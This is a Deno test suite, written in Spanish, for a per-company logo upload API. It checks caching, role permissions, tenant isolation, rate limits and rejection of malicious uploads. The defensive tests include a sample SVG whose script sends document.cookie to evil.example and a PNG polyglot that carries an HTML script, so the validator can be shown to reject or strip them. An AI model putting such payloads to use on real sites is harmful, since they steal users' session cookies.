// Logotipo por empresa por la API REAL (mismo proceso, PostgreSQL en memoria con M-X y M-Z): subir/reemplazar/quitar, lectura con ETag/304 SIN leer el binario, caché por hash, permisos por rol, aislamiento entre empresas,
// límite de tasa, subidas maliciosas (SVG con script, políglota, firma falsa, tipo falso, tamaño, cuerpo sin Content-Length) y auditoría sin contenido. Nada sale a la red.
// Uso: deno test -A tests/logotipo_api_test.ts
import assert from "node:assert/strict";
import { montar } from "./ayudas_receptor.ts";
import { fx } from "./fixtures_logotipo.ts";
import type { BdDemo } from "../src/bd.ts";
import { _cacheLogotipo, _configLogotipo } from "../src/api_logotipo.ts";
import { reenviar } from "../nube/proxy.ts";
import { EMPRESA } from "../src/mundo_demo.ts";

const URL_LOGO = "/api/empresa/logotipo", PNG = "image/png";
const txt = (b: Uint8Array) => new TextDecoder("latin1").decode(b);
const sha = async (b: Uint8Array) => [...new Uint8Array(await crypto.subtle.digest("SHA-256", b as unknown as BufferSource))].map((x) => x.toString(16).padStart(2, "0")).join("");

async function entorno() {
  const cuenta: Record<string, number> = {};
  const w = await montar(async (bd: BdDemo) => { const orig = bd.rpc; bd.rpc = async (fn, a) => { cuenta[fn] = (cuenta[fn] ?? 0) + 1; return await orig(fn, a); }; return {}; });
  const ana = await new w.Cli("ana").entrar(), luis = await new w.Cli("luis").entrar(), marta = await new w.Cli("marta").entrar(), pedro = await new w.Cli("pedro").entrar(), sofia = await new w.Cli("sofia").entrar();
  /** petición cruda con la cookie de la persona (la imagen viaja en bruto, no como JSON) */
  const raw = async (c: { cookie: string }, m: string, ruta: string, o: { cuerpo?: BodyInit | Uint8Array | null; tipo?: string; cab?: Record<string, string>; demo?: boolean } = {}) => {
    const r = await w.api(new Request("http://127.0.0.1" + ruta, { method: m, headers: { ...(o.demo === false ? {} : { "x-demo": "1" }), ...(o.tipo ? { "content-type": o.tipo } : {}), ...(c.cookie ? { cookie: c.cookie } : {}), ...(o.cab ?? {}) }, body: (o.cuerpo ?? undefined) as BodyInit | undefined, ...(o.cuerpo instanceof ReadableStream ? { duplex: "half" } : {}) } as RequestInit));
    const b = new Uint8Array(await r.arrayBuffer()); let json: Record<string, any> = {}; try { json = JSON.parse(new TextDecoder().decode(b)); } catch { /* binario o sin cuerpo */ } return { status: r.status, h: r.headers, b, json };
  };
  const subir = (c: { cookie: string }, bytes: Uint8Array, tipo = PNG, cab: Record<string, string> = {}) => raw(c, "POST", URL_LOGO, { cuerpo: bytes, tipo, cab });
  return { ...w, cuenta, ana, luis, marta, pedro, sofia, raw, subir };
}

Deno.test("logotipo API: subir, leer con ETag y Cache-Control, 304 sin leer el binario de la base, reemplazar, mismo archivo sin cambios y quitar", async () => {
  _cacheLogotipo.vaciar(); const { ana, luis, raw, subir, cuenta, bd } = await entorno();
  const est0 = await raw(ana, "GET", URL_LOGO + "/estado"); assert.equal(est0.status, 200); assert.equal(est0.json.existe, false); assert.equal(est0.json.puede_administrar, true);
  assert.equal((await raw(ana, "GET", URL_LOGO)).status, 404, "sin logotipo: 404");
  // subir
  const original = fx("PNG_CON_METADATOS"), s = await subir(ana, original); assert.equal(s.status, 201, JSON.stringify(s.json)); assert.equal(s.json.existe, true); assert.equal(s.json.version, 1); assert.equal(s.json.mime, PNG); assert.equal(s.json.ancho, 64); assert.equal(s.json.alto, 48);
  assert.ok(s.json.descartado.length > 0, "informa qué descartó"); const hash1 = s.json.sha256 as string; assert.match(hash1, /^[0-9a-f]{64}$/);
  // lo guardado es lo LIMPIO (sin el texto peligroso), y la base tiene UNA fila con ese hash
  const filas = await bd.filas<{ n: number; sha256: string; tamano: number; c: Uint8Array }>("select (select count(*)::int from public.empresa_logotipo) n, sha256, tamano, contenido c from public.empresa_logotipo limit 1"); assert.equal(filas[0].n, 1); assert.equal(filas[0].sha256, hash1);
  assert.ok(!/<script|<svg|onload/.test(txt(new Uint8Array(filas[0].c))), "el binario guardado no tiene marcado activo"); assert.equal(await sha(new Uint8Array(filas[0].c)), hash1);
  // leer: cabeceras
  const g = await raw(ana, "GET", URL_LOGO); assert.equal(g.status, 200); assert.equal(g.h.get("content-type"), PNG); assert.equal(g.h.get("etag"), `"${hash1}"`);
  assert.equal(g.h.get("cache-control"), "private, max-age=0, must-revalidate"); assert.equal(g.h.get("x-content-type-options"), "nosniff"); assert.match(g.h.get("content-security-policy") ?? "", /default-src 'none'.*sandbox/); assert.equal(g.h.get("cross-origin-resource-policy"), "same-origin");
  assert.match(g.h.get("content-disposition") ?? "", /^inline; filename="logotipo\.png"$/); assert.equal(g.h.get("content-length"), String(g.b.length)); assert.equal(await sha(g.b), hash1, "los bytes servidos son los guardados");
  const inm = await raw(ana, "GET", URL_LOGO + "?v=" + hash1); assert.equal(inm.h.get("cache-control"), "private, max-age=31536000, immutable", "con el hash vigente en la dirección, inmutable");
  assert.equal((await raw(ana, "GET", URL_LOGO + "?v=" + "0".repeat(64))).h.get("cache-control"), "private, max-age=0, must-revalidate", "con un hash viejo o inventado, solo revalida");
  // 304: ni se lee el binario de la base ni se envía cuerpo
  const antes = cuenta["fel_op_logotipo_leer"] ?? 0;
  for (const cab of [`"${hash1}"`, `W/"${hash1}"`, `"otro", "${hash1}"`, "*"]) { const r = await raw(ana, "GET", URL_LOGO, { cab: { "if-none-match": cab } }); assert.equal(r.status, 304, `If-None-Match ${cab}`); assert.equal(r.b.length, 0); assert.equal(r.h.get("etag"), `"${hash1}"`); assert.equal(r.h.get("cache-control"), "private, max-age=0, must-revalidate"); }
  assert.equal((cuenta["fel_op_logotipo_leer"] ?? 0), antes, "los 304 no leyeron el binario");
  assert.equal((await raw(ana, "GET", URL_LOGO, { cab: { "if-none-match": `"${"1".repeat(64)}"` } })).status, 200, "un ETag distinto: 200 con el contenido");
  // un segundo GET con memoria: tampoco lee el binario otra vez (mismo hash)
  const l1 = cuenta["fel_op_logotipo_leer"] ?? 0; await raw(ana, "GET", URL_LOGO); await raw(ana, "GET", URL_LOGO); assert.equal(cuenta["fel_op_logotipo_leer"] ?? 0, l1, "la imagen ya leída no se vuelve a bajar de la base mientras su hash sea el mismo");
  // mismo archivo (limpio) por otra persona: sin cambios, versión 1, 200 (no 201)
  const limpio = g.b, igual = await subir(luis, limpio); assert.equal(igual.status, 200); assert.equal(igual.json.sin_cambios, true); assert.equal(igual.json.version, 1); assert.deepEqual(igual.json.descartado, [], "un archivo ya limpio no descarta nada");
  // reemplazar
  const r2 = await subir(luis, fx("JPEG_CON_EXIF_COMENTARIO"), "image/jpeg"); assert.equal(r2.status, 201); assert.equal(r2.json.version, 2); assert.equal(r2.json.mime, "image/jpeg"); assert.notEqual(r2.json.sha256, hash1);
  assert.equal((await bd.filas<{ n: number }>("select count(*)::int n from public.empresa_logotipo"))[0].n, 1, "una sola fila por empresa tras reemplazar (sin duplicar binarios)");
  const viejo = await raw(ana, "GET", URL_LOGO + "?v=" + hash1, { cab: { "if-none-match": `"${hash1}"` } }); assert.equal(viejo.status, 200, "un ETag viejo ya no da 304"); assert.equal(viejo.h.get("content-type"), "image/jpeg"); assert.equal(viejo.h.get("etag"), `"${r2.json.sha256}"`); assert.equal(viejo.h.get("cache-control"), "private, max-age=0, must-revalidate", "con un hash viejo en la dirección NO es inmutable");
  assert.ok(!/MarcaSecreta|<script/.test(txt(viejo.b)), "el JPEG servido no lleva EXIF ni comentario");
  const est = await raw(ana, "GET", URL_LOGO + "/estado"); assert.equal(est.json.version, 2); assert.equal(est.json.sha256, r2.json.sha256);
  // quitar (POST y DELETE) y volver a subir
  const q = await raw(ana, "POST", URL_LOGO + "/quitar", { cuerpo: "{}", tipo: "application/json" }); assert.equal(q.status, 200); assert.equal(q.json.existe, false);
  assert.equal((await raw(ana, "GET", URL_LOGO)).status, 404); assert.equal((await raw(ana, "GET", URL_LOGO, { cab: { "if-none-match": `"${r2.json.sha256}"` } })).status, 404, "quitado: ni un ETag vigente da 304");
  assert.equal((await raw(ana, "POST", URL_LOGO + "/quitar", { cuerpo: "{}", tipo: "application/json" })).status, 404, "quitar otra vez: no encontrado");
  assert.equal((await subir(ana, fx("WEBP_VP8_64x48"), "image/webp")).status, 201); assert.equal((await raw(ana, "DELETE", URL_LOGO)).status, 200, "DELETE equivale a POST …/quitar");
  // auditoría: quién y qué, sin contenido
  const aud = await bd.filas<{ accion: string; datos: Record<string, unknown> }>("select accion, datos from public.auditoria where accion like 'empresa.logotipo%' order by id");
  assert.deepEqual(aud.map((a) => a.accion), ["empresa.logotipo_subido", "empresa.logotipo_reemplazado", "empresa.logotipo_quitado", "empresa.logotipo_subido", "empresa.logotipo_quitado"]);
  assert.ok(aud.every((a) => !JSON.stringify(a.datos).includes(hash1) && !/base64|contenido/.test(JSON.stringify(a.datos))), "la auditoría no lleva el hash completo ni el contenido");
  assert.ok(aud.every((a) => String(a.datos.sha256).length === 16));
});

Deno.test("logotipo API: permisos por rol (emisor y lector ven pero no administran), sin sesión, sin cabecera de la aplicación y métodos no permitidos", async () => {
  _cacheLogotipo.vaciar(); const { ana, marta, pedro, raw, subir, bd } = await entorno();
  assert.equal((await subir(ana, fx("PNG_LIMPIO_64x48"))).status, 201);
  for (const [n, c] of [["marta (emisora)", marta], ["pedro (lector)", pedro]] as const) {
    assert.equal((await raw(c, "GET", URL_LOGO)).status, 200, `${n} puede ver el logotipo`); const e = await raw(c, "GET", URL_LOGO + "/estado"); assert.equal(e.status, 200); assert.equal(e.json.puede_administrar, false, `${n} no administra`);
    const p = await subir(c, fx("PNG_ALFA_64x48")); assert.equal(p.status, 403, `${n} no sube`); assert.equal(p.json.codigo, "no_autorizado");
    assert.equal((await raw(c, "POST", URL_LOGO + "/quitar", { cuerpo: "{}", tipo: "application/json" })).status, 403, `${n} no quita`); assert.equal((await raw(c, "DELETE", URL_LOGO)).status, 403);
  }
  // la BASE también lo niega (aunque el servidor fallara): emisora y lector tienen empresa.ver pero NO empresa.logotipo
  const valido = btoa(String.fromCharCode(...fx("PNG_ALFA_64x48"))), MARTA = "00000000-0000-0000-0000-00000000a003", PEDRO = "00000000-0000-0000-0000-00000000a004";
  for (const quien of [MARTA, PEDRO]) {
    await assert.rejects(() => bd.rpc("fel_op_logotipo_guardar", { p_actor: quien, p_empresa: EMPRESA, p_mime: PNG, p_ancho: 64, p_alto: 48, p_base64: valido }), /NO_AUTORIZADO|no tienes permiso/i, "la base niega subir sin empresa.logotipo");
    await assert.rejects(() => bd.rpc("fel_op_logotipo_quitar", { p_actor: quien, p_empresa: EMPRESA }), /NO_AUTORIZADO|no tienes permiso/i, "la base niega quitar sin empresa.logotipo");
    assert.equal(((await bd.rpc("fel_op_logotipo_meta", { p_actor: quien, p_empresa: EMPRESA })) as { existe: boolean }).existe, true, "pero sí puede ver los metadatos (empresa.ver)");
  }
  assert.equal((await bd.filas<{ v: number }>("select version v from public.empresa_logotipo"))[0].v, 1, "ningún intento sin permiso cambió nada");
  // un cuerpo enorme de alguien SIN permiso se rechaza por permiso (403) sin leerse
  assert.equal((await subir(marta, new Uint8Array(2_000_000))).status, 403, "sin permiso: 403 antes de leer el cuerpo");
  // sin sesión
  const anon = { cookie: "" }; for (const [m, r] of [["GET", URL_LOGO], ["GET", URL_LOGO + "/estado"], ["POST", URL_LOGO], ["POST", URL_LOGO + "/quitar"], ["DELETE", URL_LOGO]] as const) { const x = await raw(anon, m, r, { cuerpo: m === "POST" ? fx("PNG_LIMPIO_64x48") : undefined, tipo: PNG }); assert.ok(x.status === 401 || x.status === 403, `${m} ${r} sin sesión: ${x.status}`); }
  // sin la cabecera de la aplicación (defensa CSRF: una página ajena no puede ponerla)
  assert.equal((await raw(ana, "POST", URL_LOGO, { cuerpo: fx("PNG_ALFA_64x48"), tipo: PNG, demo: false })).status, 403); assert.equal((await raw(ana, "POST", URL_LOGO + "/quitar", { cuerpo: "{}", demo: false })).status, 403); assert.equal((await raw(ana, "DELETE", URL_LOGO, { demo: false })).status, 403);
  assert.equal((await raw(ana, "PUT", URL_LOGO, { cuerpo: fx("PNG_ALFA_64x48"), tipo: PNG })).status, 405); assert.equal((await raw(ana, "PATCH", URL_LOGO)).status, 405); assert.equal((await raw(ana, "GET", URL_LOGO + "/quitar")).status, 405);
  assert.equal((await bd.filas<{ n: number }>("select count(*)::int n from public.empresa_logotipo"))[0].n, 1);
});

Deno.test("logotipo API: aislamiento entre empresas — la empresa sale de la sesión, nunca de lo que mande el navegador", async () => {
  _cacheLogotipo.vaciar(); const { ana, sofia, raw, subir, bd } = await entorno();
  const a = await subir(ana, fx("PNG_LIMPIO_64x48")); assert.equal(a.status, 201); const hashA = a.json.sha256 as string;
  // Sofía (otra empresa) no ve el de Ana, ni con el hash de Ana, ni con ETag de Ana, ni pidiendo la empresa de Ana por URL o cabecera
  assert.equal((await raw(sofia, "GET", URL_LOGO)).status, 404); assert.equal((await raw(sofia, "GET", URL_LOGO + "?v=" + hashA)).status, 404); assert.equal((await raw(sofia, "GET", URL_LOGO, { cab: { "if-none-match": `"${hashA}"` } })).status, 404, "el ETag de otra empresa no da 304");
  const emp = (await bd.filas<{ empresa_id: string }>("select empresa_id from public.empresa_logotipo"))[0].empresa_id;
  for (const ruta of [`${URL_LOGO}?empresa=${emp}`, `${URL_LOGO}?empresa_id=${emp}&v=${hashA}`, `${URL_LOGO}/estado?empresa=${emp}`]) { const r = await raw(sofia, "GET", ruta, { cab: { "x-empresa": emp, "x-empresa-id": emp } }); assert.ok(r.status === 404 || (r.status === 200 && r.json.existe === false), `${ruta}: ${r.status}`); }
  assert.equal((await raw(sofia, "GET", URL_LOGO + "/estado")).json.existe, false);
  // Sofía sube el suyo: dos filas, cada empresa lee solo el suyo
  const s = await subir(sofia, fx("JPEG_LIMPIO_64x48"), "image/jpeg"); assert.equal(s.status, 201);
  assert.equal((await bd.filas<{ n: number }>("select count(*)::int n from public.empresa_logotipo"))[0].n, 2);
  assert.equal(await sha((await raw(sofia, "GET", URL_LOGO)).b), s.json.sha256); assert.equal(await sha((await raw(ana, "GET", URL_LOGO)).b), hashA);
  // Sofía quita el suyo: el de Ana intacto
  assert.equal((await raw(sofia, "POST", URL_LOGO + "/quitar", { cuerpo: "{}", tipo: "application/json" })).status, 200); assert.equal((await raw(ana, "GET", URL_LOGO + "/estado")).json.sha256, hashA);
  // directo a la base (como un servidor comprometido): una persona no puede operar en la empresa de otra
  await assert.rejects(() => bd.rpc("fel_op_logotipo_guardar", { p_actor: "00000000-0000-0000-0000-00000000a011", p_empresa: emp, p_mime: PNG, p_ancho: 64, p_alto: 48, p_base64: "AAAA" }), /NO_AUTORIZADO|no tienes permiso/i);
  await assert.rejects(() => bd.rpc("fel_op_logotipo_quitar", { p_actor: "00000000-0000-0000-0000-00000000a011", p_empresa: emp }), /NO_AUTORIZADO|no tienes permiso/i);
  await assert.rejects(() => bd.rpc("fel_op_logotipo_meta", { p_actor: "00000000-0000-0000-0000-00000000a011", p_empresa: emp }), /NO_AUTORIZADO|no tienes permiso/i);
  await assert.rejects(() => bd.rpc("fel_op_logotipo_leer", { p_actor: "00000000-0000-0000-0000-00000000a011", p_empresa: emp, p_sha256: hashA }), /NO_AUTORIZADO|no tienes permiso/i);
  assert.equal((await raw(ana, "GET", URL_LOGO + "/estado")).json.sha256, hashA, "el logotipo de Ana sigue igual");
});

Deno.test("logotipo API: subidas maliciosas — SVG con script, políglota, firma y tipo falsos, tamaño, cuerpo sin Content-Length, dimensiones: ninguna se guarda", async () => {
  _cacheLogotipo.vaciar(); _configLogotipo.cambiosPorMinuto = 1000;   // aquí se prueban decenas de intentos: el límite de tasa se prueba aparte
  try {
  const { ana, raw, subir, bd } = await entorno(); const enc = new TextEncoder();
  const hay = async () => (await bd.filas<{ n: number }>("select count(*)::int n from public.empresa_logotipo"))[0].n;
  const svg = enc.encode('<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><script>fetch("//evil.example/?c="+document.cookie)</script></svg>');
  for (const tipo of ["image/svg+xml", PNG, "image/jpeg", "text/html", "application/octet-stream", "text/xml"]) { const r = await subir(ana, svg, tipo); assert.equal(r.status, 415, `SVG como ${tipo}: ${r.status}`); assert.equal(r.json.codigo, "svg_no_permitido"); }
  assert.equal((await subir(ana, fx("PNG_LIMPIO_64x48"), "image/svg+xml")).status, 415, "PNG real declarado como SVG");
  assert.equal((await subir(ana, enc.encode("<?xml version='1.0'?>\n" + new TextDecoder().decode(svg)), PNG)).json.codigo, "svg_no_permitido", "SVG con prólogo XML");
  // firma falsa y tipo falso
  assert.equal((await subir(ana, enc.encode("esto no es una imagen ".repeat(30)), PNG)).json.codigo, "formato_no_admitido"); assert.equal((await subir(ana, fx("GIF_64x48"), "image/gif")).json.codigo, "formato_no_admitido");
  assert.equal((await subir(ana, fx("PNG_LIMPIO_64x48"), "image/jpeg")).json.codigo, "tipo_distinto"); assert.equal((await subir(ana, fx("PNG_LIMPIO_64x48"), "application/octet-stream")).json.codigo, "tipo_no_admitido");
  assert.equal((await subir(ana, new Uint8Array(0), PNG)).json.codigo, "vacio");
  // políglotas: HTML/script después del final o dentro de un bloque ancilar → se guarda SOLO lo limpio
  const poli = new Uint8Array([...fx("PNG_LIMPIO_64x48"), ...enc.encode("<html><script>alert(document.cookie)</script></html>")]); const p = await subir(ana, poli); assert.equal(p.status, 201); assert.ok(p.json.descartado.includes("datos_despues_del_final"));
  const g = await raw(ana, "GET", URL_LOGO); assert.ok(!/<script|<html/.test(txt(g.b)) && g.b.length < poli.length, "se sirve el PNG limpio, no el políglota");
  // estructura dañada
  const roto = fx("PNG_LIMPIO_64x48").slice(); roto[40] ^= 0xff; assert.equal((await subir(ana, roto)).status, 400); assert.equal((await subir(ana, fx("PNG_16x16"))).json.codigo, "dimensiones_invalidas"); assert.equal((await subir(ana, fx("WEBP_ANIMADO"), "image/webp")).json.codigo, "webp_animado"); assert.equal((await subir(ana, fx("JPEG_CMYK"), "image/jpeg")).json.codigo, "jpeg_cmyk");
  // tamaño: por Content-Length y por cuerpo sin Content-Length (por tramos)
  const grande = new Uint8Array(300_000); grande.set(fx("PNG_LIMPIO_64x48")); const t = await subir(ana, grande); assert.equal(t.status, 413); assert.equal(t.json.codigo, "demasiado_grande");
  let enviados = 0; const flujo = new ReadableStream<Uint8Array>({ pull(c) { enviados += 50_000; c.enqueue(new Uint8Array(50_000)); if (enviados >= 5_000_000) c.close(); } });   // sin Content-Length, 5 MB prometidos
  const chunked = await raw(ana, "POST", URL_LOGO, { cuerpo: flujo, tipo: PNG, cab: {} });
  assert.equal(chunked.status, 413, `cuerpo sin Content-Length: ${chunked.status}`); assert.ok(enviados < 1_000_000, `no se leyó el cuerpo entero (${enviados} B)`);
  assert.equal(await hay(), 1, "ninguna subida maliciosa o inválida dejó rastro: solo está el PNG LIMPIO del políglota"); const guardado = (await bd.filas<{ c: Uint8Array }>("select contenido c from public.empresa_logotipo"))[0].c; assert.ok(!/<script|<html/.test(txt(new Uint8Array(guardado))));
  // la base lo vuelve a rechazar aunque el servidor fallara (llamada directa con un SVG o con firma de PNG pero tipo JPEG)
  const ANA = "00000000-0000-0000-0000-00000000a001", EMP = EMPRESA;
  const b64 = (b: Uint8Array) => btoa(String.fromCharCode(...b));
  await assert.rejects(() => bd.rpc("fel_op_logotipo_guardar", { p_actor: ANA, p_empresa: EMP, p_mime: "image/svg+xml", p_ancho: 64, p_alto: 64, p_base64: b64(svg) }), /no es una imagen/);
  await assert.rejects(() => bd.rpc("fel_op_logotipo_guardar", { p_actor: ANA, p_empresa: EMP, p_mime: "image/jpeg", p_ancho: 64, p_alto: 48, p_base64: b64(fx("PNG_LIMPIO_64x48")) }), /no es una imagen/);
  await assert.rejects(() => bd.rpc("fel_op_logotipo_guardar", { p_actor: ANA, p_empresa: EMP, p_mime: PNG, p_ancho: 64, p_alto: 48, p_base64: b64(fx("PNG_CON_METADATOS")) }), /no es una imagen/, "el PNG con <script> en un tEXt sin limpiar: la base lo rechaza");
  assert.equal(await hay(), 1, "la base rechazó los tres y sigue el PNG limpio de antes");
  } finally { _configLogotipo.cambiosPorMinuto = 6; }
});

Deno.test("logotipo API: límite de tasa por persona en subir/quitar (6 por minuto) y el 429 lleva retry-after; las lecturas no se limitan", async () => {
  _cacheLogotipo.vaciar(); const { ana, luis, raw, subir } = await entorno();
  const codigos: number[] = []; for (let i = 0; i < 8; i++) codigos.push((await subir(ana, i % 2 ? fx("PNG_ALFA_64x48") : fx("PNG_LIMPIO_64x48"))).status);
  assert.deepEqual(codigos.slice(0, 6).every((c) => c === 201 || c === 200), true, `los primeros 6 pasan: ${codigos}`); assert.deepEqual(codigos.slice(6), [429, 429], `el 7.º y el 8.º se limitan: ${codigos}`);
  const lim = await subir(ana, fx("PNG_ALFA_64x48")); assert.equal(lim.status, 429); assert.equal(lim.h.get("retry-after"), "60"); assert.equal(lim.json.codigo, "demasiadas_solicitudes");
  assert.equal((await raw(ana, "POST", URL_LOGO + "/quitar", { cuerpo: "{}", tipo: "application/json" })).status, 429, "quitar comparte el límite");
  assert.equal((await subir(luis, fx("PNG_ALFA_64x48"))).status, 200, "el límite es por persona: Luis no se ve afectado (mismo archivo que el vigente: sin cambios)");
  for (let i = 0; i < 30; i++) assert.equal((await raw(ana, "GET", URL_LOGO)).status, 200);
});

Deno.test("logotipo: el intermediario de la nube conserva el Cache-Control SOLO de la imagen del logotipo (GET, 200/304 y los dos valores exactos); todo lo demás sigue en no-store", async () => {
  const env = { FUNCION_URL: "https://funcion.example/nexa-demo", PROXY_SECRETO: "s".repeat(40) };
  const responder = (cc: string | null, status = 200, ruta = URL_LOGO, m = "GET") => reenviar(new Request("https://app.example" + ruta, { method: m, body: m === "POST" ? "{}" : undefined }), env, (async () => new Response(status === 304 ? null : "x", { status, headers: { ...(cc ? { "cache-control": cc } : {}), etag: '"abc"' } })) as typeof fetch);
  for (const cc of ["private, max-age=0, must-revalidate", "private, max-age=31536000, immutable"]) { for (const st of [200, 304]) { const r = await responder(cc, st); assert.equal(r.status, st); assert.equal(r.headers.get("cache-control"), cc, `${st} ${cc}`); assert.equal(r.headers.get("etag"), '"abc"'); } }
  for (const [cc, st, ruta, m] of [["public, max-age=3600", 200, URL_LOGO, "GET"], ["private, max-age=999999999", 200, URL_LOGO, "GET"], ["private, max-age=0, must-revalidate", 200, "/api/estado", "GET"], ["private, max-age=0, must-revalidate", 200, "/api/empresa/logotipo/estado", "GET"], ["private, max-age=0, must-revalidate", 200, "/api/empresa/logotipo/otro", "GET"],
    ["private, max-age=0, must-revalidate", 404, URL_LOGO, "GET"], ["private, max-age=0, must-revalidate", 200, URL_LOGO, "POST"], [null, 200, URL_LOGO, "GET"], ["no-store", 200, URL_LOGO, "GET"], ["private, max-age=0, must-revalidate, public", 200, URL_LOGO, "GET"]] as const) {
    const r = await responder(cc, st, ruta, m); assert.equal(r.headers.get("cache-control"), "no-store", `${m} ${ruta} ${st} «${cc}» debe seguir en no-store`);
  }
});
